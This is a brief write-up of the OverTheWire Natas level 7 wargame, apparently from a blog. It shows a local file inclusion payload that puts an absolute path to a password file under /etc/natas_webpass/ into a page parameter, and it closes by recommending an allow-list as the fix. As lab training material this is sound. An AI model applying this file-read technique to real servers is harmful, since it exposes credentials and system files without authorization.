---
layout: post
title: "Natas Level 7"
slug: natas7
categories: [overthewire, natas]
tags: [overthewire, natas, file-inclusion]
date: 2026-11-24
description: "A hint says the password is in a file under /etc/natas_webpass/."
---
## Goal

A hint says the password is in a file under `/etc/natas_webpass/`.

## Solution

```bash
# links look like index.php?page=about
# try an absolute path as the page value:
index.php?page=/etc/natas_webpass/natas8
```

## What it teaches

A parameter that picks a file is a local file inclusion bug. The server should accept only values from an allow-list.
